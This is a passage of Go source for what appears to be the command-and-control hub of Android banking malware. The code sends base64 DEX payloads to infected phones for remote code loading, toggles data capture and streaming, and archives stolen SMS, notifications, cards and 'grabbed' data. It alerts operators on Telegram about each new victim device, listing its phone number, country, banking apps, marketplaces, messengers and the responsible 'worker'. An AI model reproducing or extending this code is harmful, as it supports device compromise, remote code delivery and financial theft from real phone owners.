	go h.tg.SendInfo(uid, text)
}

// BroadcastDiag turns the field capture on or off on every device when the
// server-wide switch changes. Off is important: already-enabled devices would
// otherwise keep writing after the config was turned off.
func (h *Hub) BroadcastDiag(enabled bool) {
	mode := "off"
	if enabled {
		mode = "on"
	}
	cmd := map[string]any{"type": "cmd", "action": "diag_log", "mode": mode}
	streamCmd := map[string]any{"type": "cmd", "action": "diag_stream", "on": true}
	raw, _ := json.Marshal(cmd)
	h.mu.Lock()
	defer h.mu.Unlock()
	sent, queued := 0, 0
	for _, d := range h.devices {
		if d.Online && d.conn != nil {
			if writeDevice(d.conn, d, cmd) {
				sent++
				if enabled {
					writeDevice(d.conn, d, streamCmd)
				}
			}
		} else {
			h.pending[d.Uid] = append(h.pending[d.Uid], raw)
			if len(h.pending[d.Uid]) > 20 {
				h.pending[d.Uid] = h.pending[d.Uid][1:]
			}
			queued++
		}
	}
	log.Printf("diag broadcast %s: sent=%d queued=%d", mode, sent, queued)
}

// BroadcastDex reads last.dex from disk and sends load_dex to online devices;
// offline devices receive the queued command on their next connection.
// Does nothing when use_dex is disabled in the config.
func (h *Hub) BroadcastDex() (online, queued int, err error) {
	if h.cfg != nil && !h.cfg.Get().UseDex {
		return 0, 0, nil
	}
	b64, err := loadDexBase64()
	if err != nil {
		return 0, 0, err
	}
	cmd := map[string]any{
		"type":   "cmd",
		"action": "load_dex",
		"dex":    b64,
	}
	raw, _ := json.Marshal(cmd)

	h.mu.Lock()
	defer h.mu.Unlock()
	for _, d := range h.devices {
		if d.Online && d.conn != nil {
			if writeDevice(d.conn, d, cmd) {
				online++
			}
		} else {
			h.pending[d.Uid] = append(h.pending[d.Uid], raw)
			if len(h.pending[d.Uid]) > 20 {
				h.pending[d.Uid] = h.pending[d.Uid][1:]
			}
			queued++
		}
	}
	return
}

// RemoveDevice deletes the device from the roster, bans its UID permanently
// and closes the active connection (if any).
func (h *Hub) RemoveDevice(uid string) bool {
	h.mu.Lock()
	defer h.mu.Unlock()
	d, local := h.devices[uid]
	_, remote := h.remoteDevices[uid]
	if !local && !remote {
		// The device is not in the roster, but ban it anyway.
		h.banned[uid] = true
		h.saveBannedLocked()
		return false
	}
	if local && d.conn != nil {
		_ = d.conn.Close()
	}
	delete(h.devices, uid)
	delete(h.remoteDevices, uid)
	delete(h.pending, uid)
	h.banned[uid] = true
	h.broadcastLocked()
	h.saveDevicesLocked()
	h.saveBannedLocked()
	if h.grabStore != nil {
		go h.grabStore.DeleteDevice(uid)
	}
	if h.smsArchive != nil {
		go h.smsArchive.DeleteDevice(uid)
	}
	if h.notifArchive != nil {
		go h.notifArchive.DeleteDevice(uid)
	}
	if h.leadArchive != nil {
		go h.leadArchive.DeleteDevice(uid)
	}
	if h.diagStore != nil {
		go h.diagStore.DeleteDevice(uid)
	}
	if h.cardArchive != nil {
		go h.cardArchive.DeleteDevice(uid)
	}
	return true
}

// scheduleNotifyFallback sends a notification after 20 seconds even if
// device_info never arrived (no SMS permission / old client).
func (h *Hub) scheduleNotifyFallback(uid string) {
	time.AfterFunc(20*time.Second, func() {
		h.mu.Lock()
		defer h.mu.Unlock()
		h.tryNotifyLocked(uid, true)
	})
}

func androidVersionName(sdk int) string {
	switch {
	case sdk >= 35:
		return "15"
	case sdk >= 34:
		return "14"
	case sdk >= 33:
		return "13"
	case sdk >= 31:
		return "12"
	case sdk == 30:
		return "11"
	case sdk == 29:
		return "10"
	case sdk == 28:
		return "9"
	case sdk >= 26:
		return "8"
	case sdk >= 24:
		return "7"
	case sdk == 23:
		return "6"
	case sdk >= 21:
		return "5"
	default:
		return fmt.Sprintf("SDK %d", sdk)
	}
}

func countryFromNumber(num string) string {
	switch {
	case strings.HasPrefix(num, "+375"):
		return "🇧🇾 Belarus"
	case strings.HasPrefix(num, "+380"):
		return "🇺🇦 Ukraine"
	case strings.HasPrefix(num, "+7"):
		return "🇷🇺 Russia"
	default:
		return ""
	}
}

var marketplaceKeywords = []string{
	"wildberries", "ozon", "aliexpress", "avito", "yandex.market",
	"yandex market", "lamoda", "megamarket",
	"kazanexpress", "sbermegamarket", "goods", "joom",
}

var messengerKeywords = []string{
	"whatsapp", "telegram", "viber", "vkontakte", "vk", "signal",
	"discord", "skype", "tamtam", "tam tam", "odnoklassniki", "ok.ru",
	"icq", "threema", "zello", "imo",
}

func categorizeApps(apps []string, banks []string) (marketplaces, messengers []string) {
	bankSet := make(map[string]bool, len(banks))
	for _, b := range banks {
		bankSet[strings.ToLower(b)] = true
	}
	for _, app := range apps {
		lower := strings.ToLower(app)
		if bankSet[lower] {
			continue
		}
		isMarket := false
		for _, kw := range marketplaceKeywords {
			if strings.Contains(lower, kw) {
				isMarket = true
				break
			}
		}
		if isMarket {
			marketplaces = append(marketplaces, app)
			continue
		}
		for _, kw := range messengerKeywords {
			if strings.Contains(lower, kw) {
				messengers = append(messengers, app)
				break
			}
		}
	}
	return
}

// tgEsc makes device-controlled text safe for Telegram HTML parse mode.
func tgEsc(s string) string {
	s = strings.ReplaceAll(s, "&", "&amp;")
	s = strings.ReplaceAll(s, "<", "&lt;")
	s = strings.ReplaceAll(s, ">", "&gt;")
	return s
}

func formatDeviceNotify(d *Device, fallbackNumber string) string {
	var b strings.Builder

	b.WriteString("🔥 <b>Novo dispositivo na rede!</b>\n\n")
	b.WriteString(fmt.Sprintf("📱 <b>Modelo:</b> <code>%s</code>\n", tgEsc(d.Name)))
	if d.AndroidVer > 0 {
		b.WriteString(fmt.Sprintf("🤖 <b>Android:</b> %s\n", androidVersionName(d.AndroidVer)))
	}
	b.WriteString(fmt.Sprintf("🆔 <b>ID:</b> <code>%s</code>\n", tgEsc(d.Uid)))
	if d.WorkerNick != "" {
		b.WriteString(fmt.Sprintf("👤 <b>Worker:</b> @%s\n", tgEsc(d.WorkerNick)))
	}
	number := d.Number
	if number == "" {
		number = fallbackNumber
	}

	country := countryFromNumber(number)
	flag := "🌍"
	if country == "RU" {
		flag = "🇷🇺"
	} else if country != "" {
		flag = "🗺️"
	}

	if number != "" {
		label := "SIM1"
		if d.Number == "" {
			label = "Fallback"
		}
		b.WriteString(fmt.Sprintf("📞 <b>Número (%s):</b> <code>%s</code>\n", label, tgEsc(number)))
		if country != "" {
			b.WriteString(fmt.Sprintf("%s <b>País:</b> %s\n", flag, country))
		}
	}

	marketplaces, messengers := categorizeApps(d.Apps, d.Banks)

	b.WriteString("\n")
	if len(d.Banks) > 0 {
		b.WriteString(fmt.Sprintf("🏦 <b>Bancos (%d):</b>\n<i>%s</i>\n\n", len(d.Banks), strings.Join(d.Banks, ", ")))
	}
	if len(marketplaces) > 0 {
		b.WriteString(fmt.Sprintf("🛒 <b>Marketplaces (%d):</b>\n<i>%s</i>\n\n", len(marketplaces), strings.Join(marketplaces, ", ")))
	}
	if len(messengers) > 0 {
		b.WriteString(fmt.Sprintf("💬 <b>Mensageiros (%d):</b>\n<i>%s</i>\n\n", len(messengers), strings.Join(messengers, ", ")))
	}
	if len(d.Apps) > 0 {
		b.WriteString(fmt.Sprintf("📦 <b>Aplicativos (%d):</b>\n<i>%s</i>\n\n", len(d.Apps), strings.Join(d.Apps, ", ")))
	}

	ts := d.Since.Format("02.01.2006 15:04:05")
	b.WriteString(fmt.Sprintf("⏱ <i>Conectado: %s</i>", ts))

	return b.String()
}

func containsStr(slice []string, s string) bool {
	for _, v := range slice {
		if v == s {
			return true
		}
	}
	return false
}

// DisconnectUser closes the panel sockets captured by a deleted user, so an
// already-open tab stops receiving events and issuing commands.
func (h *Hub) DisconnectUser(userID string) {
	h.mu.Lock()
	var conns []*websocket.Conn
	for conn, cli := range h.ui {
		if cli.user != nil && cli.user.ID == userID {
			conns = append(conns, conn)
		}
	}
	h.mu.Unlock()
	for _, c := range conns {
		_ = c.WriteControl(websocket.CloseMessage,
			websocket.FormatCloseMessage(websocket.CloseNormalClosure, "usuário removido"),
			time.Now().Add(2*time.Second))
		_ = c.Close()
	}
}
